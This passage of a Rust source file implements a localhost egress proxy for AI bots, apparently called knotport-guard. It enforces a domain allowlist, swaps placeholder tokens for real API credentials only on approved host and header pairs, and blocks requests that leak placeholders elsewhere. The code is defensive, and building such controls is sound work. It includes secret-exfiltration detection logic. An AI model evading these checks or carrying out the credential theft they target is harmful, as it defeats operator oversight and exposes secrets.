#![forbid(unsafe_code)]

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::io::Write as _;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};
use thiserror::Error;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{oneshot, watch};
use zeroize::{Zeroize, ZeroizeOnDrop, Zeroizing};

const MAX_HEADER_BYTES: usize = 64 * 1024;
const MAX_BODY_INSPECT_BYTES: usize = 4 * 1024 * 1024;
const MAX_CONTROL_LINE_BYTES: usize = 256 * 1024;
const MAX_BLOCKED_EVENTS: usize = 200;

pub const DEFAULT_ALLOWED_EGRESS_DOMAINS: &[&str] = &[
    "github.com",
    "api.github.com",
    "registry.npmjs.org",
    "crates.io",
    "static.crates.io",
    "pypi.org",
    "files.pythonhosted.org",
    "api.anthropic.com",
    "api.openai.com",
    "chatgpt.com",
    "oauth2.googleapis.com",
    "generativelanguage.googleapis.com",
    "localhost",
    "127.0.0.1",
    "::1",
];

#[derive(Debug, Error)]
pub enum ProxyError {
    #[error("proxy I/O error: {0}")]
    Io(#[from] std::io::Error),
    #[error("unsupported platform for Unix domain control socket")]
    UnsupportedControlSocket,
}

#[derive(Clone, Zeroize, ZeroizeOnDrop)]
pub struct SecretInjectionRule {
    #[zeroize(skip)]
    pub id: String,
    #[zeroize(skip)]
    pub bot_id: Option<String>,
    pub placeholder: Zeroizing<String>,
    #[zeroize(skip)]
    pub target_host: String,
    #[zeroize(skip)]
    pub header_name: String,
    pub real_secret: Zeroizing<String>,
}

impl SecretInjectionRule {
    pub fn new(
        placeholder: impl Into<String>,
        target_host: impl Into<String>,
        header_name: impl Into<String>,
        real_secret: impl Into<String>,
    ) -> Self {
        Self::with_id(
            String::new(),
            None,
            placeholder,
            target_host,
            header_name,
            real_secret,
        )
    }

    pub fn with_id(
        id: impl Into<String>,
        bot_id: Option<String>,
        placeholder: impl Into<String>,
        target_host: impl Into<String>,
        header_name: impl Into<String>,
        real_secret: impl Into<String>,
    ) -> Self {
        Self {
            id: id.into(),
            bot_id,
            placeholder: Zeroizing::new(placeholder.into()),
            target_host: normalize_host(&target_host.into()),
            header_name: header_name.into(),
            real_secret: Zeroizing::new(real_secret.into()),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum AllowDomainScope {
    Once,
    Bot,
    Global,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BlockedDomainEvent {
    pub event_id: String,
    pub domain: String,
    pub method: String,
    pub timestamp: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "event", rename_all = "snake_case")]
pub enum ProxyAuditEvent {
    Allowed {
        domain: String,
        method: String,
    },
    DomainBlocked {
        domain: String,
    },
    CredentialInjected {
        target_host: String,
        header_name: String,
    },
    CredentialExfiltrationBlocked {
        domain: String,
        expected_host: String,
    },
}

#[derive(Clone)]
pub struct ProxyConfig {
    pub allowed_domains: Vec<String>,
    pub secret_rules: Vec<SecretInjectionRule>,
    pub audit_events: Arc<Mutex<Vec<ProxyAuditEvent>>>,
}

impl ProxyConfig {
    pub fn with_default_allowlist(extra_domains: Vec<String>) -> Self {
        let mut allowed: Vec<String> = DEFAULT_ALLOWED_EGRESS_DOMAINS
            .iter()
            .map(|d| (*d).to_string())
            .collect();
        for d in extra_domains {
            let norm = normalize_host(&d);
            if !norm.is_empty() && !allowed.contains(&norm) {
                allowed.push(norm);
            }
        }
        Self {
            allowed_domains: allowed,
            secret_rules: Vec::new(),
            audit_events: Arc::new(Mutex::new(Vec::new())),
        }
    }

    pub fn is_domain_allowed(&self, host: &str) -> bool {
        let norm = normalize_host(host);
        if norm.is_empty() {
            return false;
        }
        domain_matches_list(&norm, &self.allowed_domains)
    }
}

struct ProxyRuntimeState {
    allowed_domains: Vec<String>,
    bot_allowed_domains: BTreeMap<String, Vec<String>>,
    once_allowed_domains: HashMap<String, usize>,
    secret_rules: Vec<SecretInjectionRule>,
    blocked_events: Vec<BlockedDomainEvent>,
    audit_events: Arc<Mutex<Vec<ProxyAuditEvent>>>,
    next_event_seq: AtomicU64,
}

impl ProxyRuntimeState {
    fn from_config(config: ProxyConfig) -> Self {
        let mut normalized = Vec::new();
        for domain in config.allowed_domains {
            let norm = normalize_host(&domain);
            if !norm.is_empty() && !normalized.contains(&norm) {
                normalized.push(norm);
            }
        }
        Self {
            allowed_domains: normalized,
            bot_allowed_domains: BTreeMap::new(),
            once_allowed_domains: HashMap::new(),
            secret_rules: config.secret_rules,
            blocked_events: Vec::new(),
            audit_events: config.audit_events,
            next_event_seq: AtomicU64::new(1),
        }
    }

    fn emit_audit(&self, event: ProxyAuditEvent) {
        if let Ok(mut guard) = self.audit_events.lock() {
            guard.push(event);
        }
    }

    fn effective_allowed_domains(&self) -> Vec<String> {
        let mut set = BTreeSet::new();
        for d in &self.allowed_domains {
            set.insert(d.clone());
        }
        for domains in self.bot_allowed_domains.values() {
            for d in domains {
                set.insert(d.clone());
            }
        }
        set.into_iter().collect()
    }

    fn set_allowed_domains(&mut self, domains: Vec<String>) -> Vec<String> {
        let mut next = Vec::new();
        for domain in domains {
            let norm = normalize_host(&domain);
            if !norm.is_empty() && !next.contains(&norm) {
                next.push(norm);
            }
        }
        self.allowed_domains = next;
        self.effective_allowed_domains()
    }

    fn allow_domain(
        &mut self,
        domain: &str,
        scope: AllowDomainScope,
        bot_id: Option<&str>,
    ) -> Vec<String> {
        let norm = normalize_host(domain);
        if norm.is_empty() {
            return self.effective_allowed_domains();
        }
        match scope {
            AllowDomainScope::Global => {
                if !self.allowed_domains.contains(&norm) {
                    self.allowed_domains.push(norm.clone());
                }
            }
            AllowDomainScope::Bot => {
                let key = bot_id.unwrap_or("__default_bot__").to_string();
                let entry = self.bot_allowed_domains.entry(key).or_default();
                if !entry.contains(&norm) {
                    entry.push(norm.clone());
                }
            }
            AllowDomainScope::Once => {
                let count = self.once_allowed_domains.entry(norm.clone()).or_insert(0);
                *count = count.saturating_add(1);
            }
        }
        self.blocked_events.retain(|ev| ev.domain != norm);
        self.effective_allowed_domains()
    }

    fn check_and_consume_domain_allowed(&mut self, host: &str) -> bool {
        let norm = normalize_host(host);
        if norm.is_empty() {
            return false;
        }
        if domain_matches_list(&norm, &self.allowed_domains) {
            return true;
        }
        for domains in self.bot_allowed_domains.values() {
            if domain_matches_list(&norm, domains) {
                return true;
            }
        }
        if let Some(count) = self.once_allowed_domains.get_mut(&norm) {
            if *count > 0 {
                *count -= 1;
                if *count == 0 {
                    self.once_allowed_domains.remove(&norm);
                }
                return true;
            }
        }
        let wildcard_match = self
            .once_allowed_domains
            .iter()
            .find(|(pat, count)| **count > 0 && domain_matches_pattern(&norm, pat))
            .map(|(pat, _)| pat.clone());
        if let Some(pat) = wildcard_match {
            if let Some(count) = self.once_allowed_domains.get_mut(&pat) {
                *count = count.saturating_sub(1);
                if *count == 0 {
                    self.once_allowed_domains.remove(&pat);
                }
            }
            return true;
        }
        false
    }

    fn record_blocked_event(&mut self, domain: &str, method: &str) -> BlockedDomainEvent {
        let now_ms = unix_now_ms();
        let seq = self.next_event_seq.fetch_add(1, Ordering::Relaxed);
        let event = BlockedDomainEvent {
            event_id: format!("blk_{now_ms}_{seq}"),
            domain: domain.to_string(),
            method: method.to_string(),
            timestamp: now_ms,
        };
        self.blocked_events.push(event.clone());
        if self.blocked_events.len() > MAX_BLOCKED_EVENTS {
            let overflow = self.blocked_events.len() - MAX_BLOCKED_EVENTS;
            self.blocked_events.drain(0..overflow);
        }
        event
    }

    fn dismiss_blocked_event(&mut self, event_id: Option<&str>, domain: Option<&str>) -> usize {
        let before = self.blocked_events.len();
        let norm_domain = domain.map(normalize_host).filter(|d| !d.is_empty());
        self.blocked_events.retain(|ev| {
            let matches_id = event_id.is_some_and(|id| ev.event_id == id);
            let matches_domain = norm_domain.as_deref().is_some_and(|d| ev.domain == d);
            !(matches_id || matches_domain)
        });
        before.saturating_sub(self.blocked_events.len())
    }

    fn register_secret_rule(&mut self, rule: SecretInjectionRule) -> usize {
        if !rule.id.is_empty() {
            self.secret_rules.retain(|existing| existing.id != rule.id);
        }
        self.secret_rules.push(rule);
        self.secret_rules.len()
    }

    fn revoke_secret_rule(&mut self, id: &str) -> (usize, usize) {
        let before = self.secret_rules.len();
        self.secret_rules.retain(|rule| rule.id != id);
        let removed = before.saturating_sub(self.secret_rules.len());
        (removed, self.secret_rules.len())
    }

    fn revoke_bot_rules(&mut self, bot_id: &str) -> (usize, usize) {
        let before = self.secret_rules.len();
        self.secret_rules
            .retain(|rule| rule.bot_id.as_deref() != Some(bot_id));
        let removed = before.saturating_sub(self.secret_rules.len());
        self.bot_allowed_domains.remove(bot_id);
        (removed, self.secret_rules.len())
    }
}

fn domain_matches_pattern(norm_host: &str, pattern: &str) -> bool {
    let pat = normalize_host(pattern);
    if pat == "*" || norm_host == pat {
        return true;
    }
    if let Some(suffix) = pat.strip_prefix("*.") {
        return norm_host.ends_with(&format!(".{suffix}"));
    }
    false
}

fn domain_matches_list(norm_host: &str, list: &[String]) -> bool {
    list.iter()
        .any(|pattern| domain_matches_pattern(norm_host, pattern))
}

fn unix_now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

pub struct RunningProxy {
    addr: SocketAddr,
    shutdown_tx: Option<oneshot::Sender<()>>,
    handle: tokio::task::JoinHandle<()>,
}

impl RunningProxy {
    pub fn addr(&self) -> SocketAddr {
        self.addr
    }

    pub async fn shutdown(mut self) {
        if let Some(tx) = self.shutdown_tx.take() {
            let _ = tx.send(());
        }
        let _ = self.handle.await;
    }
}

/// Starts the localhost zero-knowledge credential-injecting egress proxy on `bind_addr` (use `127.0.0.1:0` for ephemeral port).
pub async fn start_proxy(
    bind_addr: SocketAddr,
    config: ProxyConfig,
) -> Result<RunningProxy, ProxyError> {
    let listener = TcpListener::bind(bind_addr).await?;
    let addr = listener.local_addr()?;
    let state = Arc::new(Mutex::new(ProxyRuntimeState::from_config(config)));
    let (shutdown_tx, mut shutdown_rx) = oneshot::channel();

    let handle = tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut shutdown_rx => {
                    break;
                }
                accepted = listener.accept() => {
                    match accepted {
                        Ok((stream, _peer)) => {
                            let st = Arc::clone(&state);
                            tokio::spawn(async move {
                                let _ = handle_connection(stream, st).await;
                            });
                        }
                        Err(_) => break,
                    }
                }
            }
        }
    });

    Ok(RunningProxy {
        addr,
        shutdown_tx: Some(shutdown_tx),
        handle,
    })
}

#[derive(Deserialize)]
#[serde(tag = "op", rename_all = "snake_case")]
enum ControlRequest {
    SetAllowedDomains {
        domains: Vec<String>,
    },
    AllowDomain {
        domain: String,
        #[serde(default = "default_allow_scope")]
        scope: AllowDomainScope,
        #[serde(rename = "botId", alias = "bot_id")]
        bot_id: Option<String>,
    },
    RegisterSecretRule {
        id: String,
        #[serde(rename = "botId", alias = "bot_id")]
        bot_id: Option<String>,
        placeholder: String,
        #[serde(rename = "targetHost", alias = "target_host")]
        target_host: String,
        #[serde(rename = "headerName", alias = "header_name")]
        header_name: String,
        #[serde(rename = "realSecret", alias = "real_secret")]
        real_secret: String,
    },
    RevokeSecretRule {
        id: String,
    },
    RevokeBotRules {
        #[serde(rename = "botId", alias = "bot_id")]
        bot_id: String,
    },
    ListBlockedEvents,
    DismissBlockedEvent {
        #[serde(rename = "eventId", alias = "event_id")]
        event_id: Option<String>,
        domain: Option<String>,
    },
    Health,
    Shutdown,
}

fn default_allow_scope() -> AllowDomainScope {
    AllowDomainScope::Once
}

#[cfg(unix)]
struct SocketCleanupGuard {
    path: PathBuf,
    dev: u64,
    ino: u64,
}

#[cfg(unix)]
impl SocketCleanupGuard {
    fn capture(path: PathBuf) -> Option<Self> {
        use std::os::unix::fs::MetadataExt;
        let meta = std::fs::symlink_metadata(&path).ok()?;
        Some(Self {
            path,
            dev: meta.dev(),
            ino: meta.ino(),
        })
    }
}

#[cfg(unix)]
impl Drop for SocketCleanupGuard {
    fn drop(&mut self) {
        use std::os::unix::fs::MetadataExt;
        // Only unlink if the socket on disk is still the exact inode bound by this instance.
        if let Ok(meta) = std::fs::symlink_metadata(&self.path) {
            if meta.dev() == self.dev && meta.ino() == self.ino {
                let _ = std::fs::remove_file(&self.path);
            }
        }
    }
}

#[cfg(unix)]
async fn recv_optional_signal(sig: &mut Option<tokio::signal::unix::Signal>) {
    match sig {
        Some(stream) => {
            let _ = stream.recv().await;
        }
        None => std::future::pending::<()>().await,
    }
}

/// Runs the long-lived `knotport-guard proxy` daemon bound exclusively to `127.0.0.1:<port>`
/// with a `0o600` Unix domain control socket. Prints a single JSON startup line to stdout.
#[cfg(unix)]
pub async fn run_proxy_daemon(
    port: u16,
    control_socket: PathBuf,
    extra_allow_domains: Vec<String>,
    parent_pid: Option<u32>,
) -> Result<(), ProxyError> {
    use std::os::unix::fs::PermissionsExt;
    use tokio::net::UnixListener;
    use tokio::signal::unix::{signal, SignalKind};

    let (shutdown_tx, mut shutdown_rx) = watch::channel(false);

    // Install signal handlers before arming parent watchers (Linux PR_SET_PDEATHSIG delivers SIGTERM).
    let mut sigterm = signal(SignalKind::terminate()).ok();
    let mut sigint = signal(SignalKind::interrupt()).ok();

    let _parent_watch = crate::parent_watch::arm_parent_watchers(parent_pid, shutdown_tx.clone());
    if *shutdown_rx.borrow() {
        return Ok(());
    }

    let bind_addr = SocketAddr::from(([127, 0, 0, 1], port));
    let tcp_listener = TcpListener::bind(bind_addr).await?;
    let actual_port = tcp_listener.local_addr()?.port();

    if let Some(parent) = control_socket.parent() {
        if !parent.as_os_str().is_empty() && !parent.exists() {
            std::fs::create_dir_all(parent)?;
            let _ = std::fs::set_permissions(parent, std::fs::Permissions::from_mode(0o700));
        }
    }
    if control_socket.exists() {
        let _ = std::fs::remove_file(&control_socket);
    }

    let unix_listener = UnixListener::bind(&control_socket)?;
    std::fs::set_permissions(&control_socket, std::fs::Permissions::from_mode(0o600))?;
    let _socket_guard = SocketCleanupGuard::capture(control_socket.clone());

    let state = Arc::new(Mutex::new(ProxyRuntimeState::from_config(
        ProxyConfig::with_default_allowlist(extra_allow_domains),
    )));

    let ready_line = serde_json::json!({
        "ready": true,
        "port": actual_port,
        "controlSocket": control_socket.to_string_lossy(),
        "pid": std::process::id(),
    });
    println!("{ready_line}");
    let _ = std::io::stdout().flush();

    loop {
        if *shutdown_rx.borrow() {
            break;
        }
        tokio::select! {
            biased;
            _ = recv_optional_signal(&mut sigterm) => {
                let _ = shutdown_tx.send(true);
                break;
            }
            _ = recv_optional_signal(&mut sigint) => {
                let _ = shutdown_tx.send(true);
                break;
            }
            changed = shutdown_rx.changed() => {
                if changed.is_err() || *shutdown_rx.borrow() {
                    break;
                }
            }
            accepted_tcp = tcp_listener.accept() => {
                match accepted_tcp {
                    Ok((stream, _peer)) => {
                        let st = Arc::clone(&state);
                        tokio::spawn(async move {
                            let _ = handle_connection(stream, st).await;
                        });
                    }
                    Err(_) => break,
                }
            }
            accepted_ctl = unix_listener.accept() => {
                match accepted_ctl {
                    Ok((stream, _peer)) => {
                        let st = Arc::clone(&state);
                        let tx = shutdown_tx.clone();
                        tokio::spawn(async move {
                            let _ = handle_control_connection(stream, st, actual_port, tx).await;
                        });
                    }
                    Err(_) => break,
                }
            }
        }
    }

    drop(tcp_listener);
    drop(unix_listener);

    // Explicitly wipe all rules from memory on daemon exit.
    if let Ok(mut guard) = state.lock() {
        guard.secret_rules.clear();
    }

    Ok(())
}

#[cfg(not(unix))]
pub async fn run_proxy_daemon(
    _port: u16,
    _control_socket: PathBuf,
    _extra_allow_domains: Vec<String>,
    _parent_pid: Option<u32>,
) -> Result<(), ProxyError> {
    Err(ProxyError::UnsupportedControlSocket)
}

#[cfg(unix)]
async fn handle_control_connection(
    stream: tokio::net::UnixStream,
    state: Arc<Mutex<ProxyRuntimeState>>,
    proxy_port: u16,
    shutdown_tx: watch::Sender<bool>,
) -> Result<(), ProxyError> {
    let (read_half, mut write_half) = stream.into_split();
    let mut reader = BufReader::new(read_half);

    loop {
        let mut raw_line = Zeroizing::new(Vec::new());
        let n = reader.read_until(b'\n', &mut raw_line).await?;
        if n == 0 {
            break;
        }
        if raw_line.len() > MAX_CONTROL_LINE_BYTES {
            let err = serde_json::json!({"ok": false, "error": "CONTROL_LINE_TOO_LARGE"});
            write_half.write_all(format!("{err}\n").as_bytes()).await?;
            break;
        }

        let line_str = match std::str::from_utf8(&raw_line) {
            Ok(s) => s.trim(),
            Err(_) => {
                let err = serde_json::json!({"ok": false, "error": "INVALID_UTF8"});
                write_half.write_all(format!("{err}\n").as_bytes()).await?;
                continue;
            }
        };
        if line_str.is_empty() {
            continue;
        }

        let (response, trigger_shutdown) = process_control_command(line_str, &state, proxy_port);
        drop(raw_line);

        write_half
            .write_all(format!("{response}\n").as_bytes())
            .await?;
        write_half.flush().await?;

        if trigger_shutdown {
            let _ = shutdown_tx.send(true);
            break;
        }
    }

    Ok(())
}

#[cfg(unix)]
fn process_control_command(
    line: &str,
    state: &Arc<Mutex<ProxyRuntimeState>>,
    proxy_port: u16,
) -> (serde_json::Value, bool) {
    let req: ControlRequest = match serde_json::from_str(line) {
        Ok(r) => r,
        Err(e) => {
            return (
                serde_json::json!({
                    "ok": false,
                    "error": "INVALID_CONTROL_COMMAND",
                    "detail": e.to_string(),
                }),
                false,
            );
        }
    };

    let Ok(mut guard) = state.lock() else {
        return (
            serde_json::json!({
                "ok": false,
                "error": "STATE_LOCK_POISONED",
            }),
            false,
        );
    };

    match req {
        ControlRequest::SetAllowedDomains { domains } => {
            let allowed = guard.set_allowed_domains(domains);
            (
                serde_json::json!({
                    "ok": true,
                    "allowedDomains": allowed,
                }),
                false,
            )
        }
        ControlRequest::AllowDomain {
            domain,
            scope,
            bot_id,
        } => {
            let norm = normalize_host(&domain);
            if norm.is_empty() {
                return (
                    serde_json::json!({
                        "ok": false,
                        "error": "EMPTY_DOMAIN",
                    }),
                    false,
                );
            }
            let allowed = guard.allow_domain(&norm, scope, bot_id.as_deref());
            (
                serde_json::json!({
                    "ok": true,
                    "domain": norm,
                    "scope": scope,
                    "allowedDomains": allowed,
                }),
                false,
            )
        }
        ControlRequest::RegisterSecretRule {
            id,
            bot_id,
            placeholder,
            target_host,
            header_name,
            real_secret,
        } => {
            let placeholder = Zeroizing::new(placeholder);
            let real_secret = Zeroizing::new(real_secret);
            let norm_host = normalize_host(&target_host);
            if id.trim().is_empty()
                || placeholder.is_empty()
                || norm_host.is_empty()
                || header_name.trim().is_empty()
                || real_secret.is_empty()
            {
                return (
                    serde_json::json!({
                        "ok": false,
                        "error": "INVALID_SECRET_RULE",
                    }),
                    false,
                );
            }
            let rule = SecretInjectionRule {
                id: id.clone(),
                bot_id,
                placeholder,
                target_host: norm_host,
                header_name: header_name.trim().to_string(),
                real_secret,
            };
            let rule_count = guard.register_secret_rule(rule);
            (
                serde_json::json!({
                    "ok": true,
                    "id": id,
                    "ruleCount": rule_count,
                }),
                false,
            )
        }
        ControlRequest::RevokeSecretRule { id } => {
            let (removed, rule_count) = guard.revoke_secret_rule(&id);
            (
                serde_json::json!({
                    "ok": true,
                    "id": id,
                    "removed": removed,
                    "ruleCount": rule_count,
                }),
                false,
            )
        }
        ControlRequest::RevokeBotRules { bot_id } => {
            let (removed, rule_count) = guard.revoke_bot_rules(&bot_id);
            (
                serde_json::json!({
                    "ok": true,
                    "botId": bot_id,
                    "removed": removed,
                    "ruleCount": rule_count,
                }),
                false,
            )
        }
        ControlRequest::ListBlockedEvents => (
            serde_json::json!({
                "ok": true,
                "events": guard.blocked_events,
            }),
            false,
        ),
        ControlRequest::DismissBlockedEvent { event_id, domain } => {
            let removed = guard.dismiss_blocked_event(event_id.as_deref(), domain.as_deref());
            (
                serde_json::json!({
                    "ok": true,
                    "removed": removed,
                }),
                false,
            )
        }
        ControlRequest::Health => (
            serde_json::json!({
                "ok": true,
                "ready": true,
                "port": proxy_port,
                "pid": std::process::id(),
                "allowedDomains": guard.effective_allowed_domains(),
                "ruleCount": guard.secret_rules.len(),
                "blockedEventCount": guard.blocked_events.len(),
            }),
            false,
        ),
        ControlRequest::Shutdown => (
            serde_json::json!({
                "ok": true,
                "shuttingDown": true,
            }),
            true,
        ),
    }
}

async fn handle_connection(
    mut client: TcpStream,
    state: Arc<Mutex<ProxyRuntimeState>>,
) -> Result<(), ProxyError> {
    let mut buf = Zeroizing::new(Vec::with_capacity(4096));
    let header_end = loop {
        let mut chunk = Zeroizing::new([0u8; 2048]);
        let n = client.read(&mut *chunk).await?;
        if n == 0 {
            return Ok(());
        }
        buf.extend_from_slice(&chunk[..n]);
        if let Some(pos) = find_subslice(&buf, b"\r\n\r\n") {
            break pos + 4;
        }
        if buf.len() > MAX_HEADER_BYTES {
            write_json_error(
                &mut client,
                "431 Request Header Fields Too Large",
                r#"{"error":"HEADERS_TOO_LARGE"}"#,
            )
            .await?;
            return Ok(());
        }
    };

    let head_str = match std::str::from_utf8(&buf[..header_end - 4]) {
        Ok(s) => s,
        Err(_) => {
            write_json_error(
                &mut client,
                "400 Bad Request",
                r#"{"error":"INVALID_HTTP_ENCODING"}"#,
            )
            .await?;
            return Ok(());
        }
    };

    let mut lines = head_str.split("\r\n");
    let Some(request_line) = lines.next() else {
        return Ok(());
    };
    let parts: Vec<&str> = request_line.split_whitespace().collect();
    if parts.len() < 3 {
        write_json_error(
            &mut client,
            "400 Bad Request",
            r#"{"error":"MALFORMED_REQUEST_LINE"}"#,
        )
        .await?;
        return Ok(());
    }

    let method = parts[0];
    let target = parts[1];
    let version = parts[2];

    if method.eq_ignore_ascii_case("CONNECT") {
        handle_connect(client, target, state).await
    } else {
        let headers: Vec<(String, Zeroizing<String>)> = lines
            .filter_map(|line| {
                let (k, v) = line.split_once(':')?;
                Some((k.trim().to_string(), Zeroizing::new(v.trim().to_string())))
            })
            .collect();
        let initial_body = Zeroizing::new(buf[header_end..].to_vec());
        handle_plain_http(
            client,
            method,
            target,
            version,
            headers,
            initial_body,
            state,
        )
        .await
    }
}

async fn handle_connect(
    mut client: TcpStream,
    authority: &str,
    state: Arc<Mutex<ProxyRuntimeState>>,
) -> Result<(), ProxyError> {
    let (host, port) = parse_host_port(authority, 443);
    let norm_host = normalize_host(&host);

    let allowed = {
        let Ok(mut guard) = state.lock() else {
            return Ok(());
        };
        if guard.check_and_consume_domain_allowed(&norm_host) {
            true
        } else {
            guard.record_blocked_event(&norm_host, "CONNECT");
            guard.emit_audit(ProxyAuditEvent::DomainBlocked {
                domain: norm_host.clone(),
            });
            false
        }
    };

    if !allowed {
        let body = serde_json::json!({
            "error": "EGRESS_DOMAIN_BLOCKED",
            "domain": norm_host,
        })
        .to_string();
        write_json_error(&mut client, "403 Forbidden", &body).await?;
        return Ok(());
    }

    let mut upstream = match TcpStream::connect((norm_host.as_str(), port)).await {
        Ok(s) => s,
        Err(_) => {
            write_json_error(
                &mut client,
                "502 Bad Gateway",
                r#"{"error":"UPSTREAM_CONNECT_FAILED"}"#,
            )
            .await?;
            return Ok(());
        }
    };

    if let Ok(guard) = state.lock() {
        guard.emit_audit(ProxyAuditEvent::Allowed {
            domain: norm_host,
            method: "CONNECT".into(),
        });
    }

    client
        .write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        .await?;
    let _ = tokio::io::copy_bidirectional(&mut client, &mut upstream).await;
    Ok(())
}

enum PolicyCheckOutcome {
    ExfiltrationBlocked,
    DomainBlocked,
    Allow {
        injected_headers: Vec<(String, Zeroizing<String>)>,
    },
}

fn evaluate_http_policy_and_inject(
    state: &mut ProxyRuntimeState,
    method: &str,
    target: &str,
    norm_host: &str,
    headers: &[(String, Zeroizing<String>)],
    body: &Zeroizing<Vec<u8>>,
) -> PolicyCheckOutcome {
    // Evaluate zero-knowledge secret exfiltration BEFORE domain allowlist so placeholder leakage
    // to any unauthorized host, URL, body, or non-matching header is always explicitly blocked.
    let mut unique_placeholders: Vec<Zeroizing<String>> = Vec::new();
    for rule in &state.secret_rules {
        if rule.placeholder.is_empty() {
            continue;
        }
        if !unique_placeholders
            .iter()
            .any(|existing| existing.as_str() == rule.placeholder.as_str())
        {
            unique_placeholders.push(rule.placeholder.clone());
        }
    }

    for ph in &unique_placeholders {
        let ph_str = ph.as_str();
        let in_url = target.contains(ph_str);
        let in_body = find_subslice(body.as_slice(), ph_str.as_bytes()).is_some();
        let matching_headers: Vec<&str> = headers
            .iter()
            .filter(|(_, v)| v.as_str().contains(ph_str))
            .map(|(k, _)| k.as_str())
            .collect();

        if !in_url && !in_body && matching_headers.is_empty() {
            continue;
        }

        let host_rules: Vec<&SecretInjectionRule> = state
            .secret_rules
            .iter()
            .filter(|r| r.placeholder.as_str() == ph_str && r.target_host == norm_host)
            .collect();

        let expected_host = state
            .secret_rules
            .iter()
            .find(|r| r.placeholder.as_str() == ph_str)
            .map(|r| r.target_host.clone())
            .unwrap_or_default();

        let has_disallowed_header = matching_headers.iter().any(|hdr| {
            !host_rules
                .iter()
                .any(|r| hdr.eq_ignore_ascii_case(&r.header_name))
        });

        if host_rules.is_empty() || in_url || in_body || has_disallowed_header {
            state.emit_audit(ProxyAuditEvent::CredentialExfiltrationBlocked {
                domain: norm_host.to_string(),
                expected_host,
            });
            return PolicyCheckOutcome::ExfiltrationBlocked;
        }
    }

    if !state.check_and_consume_domain_allowed(norm_host) {
        state.record_blocked_event(norm_host, method);
        state.emit_audit(ProxyAuditEvent::DomainBlocked {
            domain: norm_host.to_string(),
        });
        return PolicyCheckOutcome::DomainBlocked;
    }

    let mut injected_headers = Vec::with_capacity(headers.len());
    for (k, v) in headers {
        let mut final_val = Zeroizing::new(v.as_str().to_string());
        for rule in &state.secret_rules {
            if norm_host == rule.target_host
                && k.eq_ignore_ascii_case(&rule.header_name)
                && !rule.placeholder.is_empty()
                && final_val.contains(rule.placeholder.as_str())
            {
                let replaced = Zeroizing::new(
                    final_val.replace(rule.placeholder.as_str(), rule.real_secret.as_str()),
                );
                final_val = replaced;
                state.emit_audit(ProxyAuditEvent::CredentialInjected {
                    target_host: rule.target_host.clone(),
                    header_name: k.clone(),
                });
            }
        }
        injected_headers.push((k.clone(), final_val));
    }

    PolicyCheckOutcome::Allow { injected_headers }
}

async fn handle_plain_http(
    mut client: TcpStream,
    method: &str,
    target: &str,
    version: &str,
    headers: Vec<(String, Zeroizing<String>)>,
    mut body: Zeroizing<Vec<u8>>,
    state: Arc<Mutex<ProxyRuntimeState>>,
) -> Result<(), ProxyError> {
    let (dest_host, dest_port, origin_path) = match parse_http_target(target, &headers) {
        Some(parsed) => parsed,
        None => {
            write_json_error(
                &mut client,
                "400 Bad Request",
                r#"{"error":"INVALID_PROXY_TARGET"}"#,
            )
            .await?;
            return Ok(());
        }
    };

    let norm_host = normalize_host(&dest_host);

    // Reject Host header mismatch against absolute URI host (prevents request smuggling).
    if let Some((_, host_hdr)) = headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("host")) {
        let (hdr_host, _) = parse_host_port(host_hdr.as_str(), dest_port);
        if normalize_host(&hdr_host) != norm_host {
            write_json_error(
                &mut client,
                "400 Bad Request",
                r#"{"error":"HOST_HEADER_MISMATCH"}"#,
            )
            .await?;
            return Ok(());
        }
    }

    // Read body if Content-Length is specified so placeholders in body are also inspected.
    let content_length = headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("content-length"))
        .and_then(|(_, v)| v.as_str().parse::<usize>().ok())
        .unwrap_or(0);

    if content_length > MAX_BODY_INSPECT_BYTES {
        write_json_error(
            &mut client,
            "413 Payload Too Large",
            r#"{"error":"BODY_TOO_LARGE"}"#,
        )
        .await?;
        return Ok(());
    }

    while body.len() < content_length {
        let mut chunk = Zeroizing::new([0u8; 4096]);
        let remaining = content_length - body.len();
        let to_read = remaining.min(chunk.len());
        let n = client.read(&mut chunk[..to_read]).await?;
        if n == 0 {
            break;
        }
        body.extend_from_slice(&chunk[..n]);
    }

    let outcome = {
        let Ok(mut guard) = state.lock() else {
            return Ok(());
        };
        evaluate_http_policy_and_inject(&mut guard, method, target, &norm_host, &headers, &body)
    };

    let injected_headers = match outcome {
        PolicyCheckOutcome::ExfiltrationBlocked => {
            let err_body = serde_json::json!({
                "error": "SECRET_EXFILTRATION_BLOCKED",
                "domain": norm_host,
            })
            .to_string();
            write_json_error(&mut client, "403 Forbidden", &err_body).await?;
            return Ok(());
        }
        PolicyCheckOutcome::DomainBlocked => {
            let err_body = serde_json::json!({
                "error": "EGRESS_DOMAIN_BLOCKED",
                "domain": norm_host,
            })
            .to_string();
            write_json_error(&mut client, "403 Forbidden", &err_body).await?;
            return Ok(());
        }
        PolicyCheckOutcome::Allow { injected_headers } => injected_headers,
    };

    // Build outgoing upstream request in a Zeroizing buffer, injecting real secrets ONLY on matching host + header.
    let mut outbound = Zeroizing::new(Vec::with_capacity(1024 + body.len()));
    outbound.extend_from_slice(format!("{method} {origin_path} {version}\r\n").as_bytes());

    let mut has_host_header = false;
    for (k, final_val) in &injected_headers {
        if k.eq_ignore_ascii_case("proxy-connection") || k.eq_ignore_ascii_case("connection") {
            continue;
        }
        if k.eq_ignore_ascii_case("host") {
            has_host_header = true;
        }
        outbound.extend_from_slice(k.as_bytes());
        outbound.extend_from_slice(b": ");
        outbound.extend_from_slice(final_val.as_bytes());
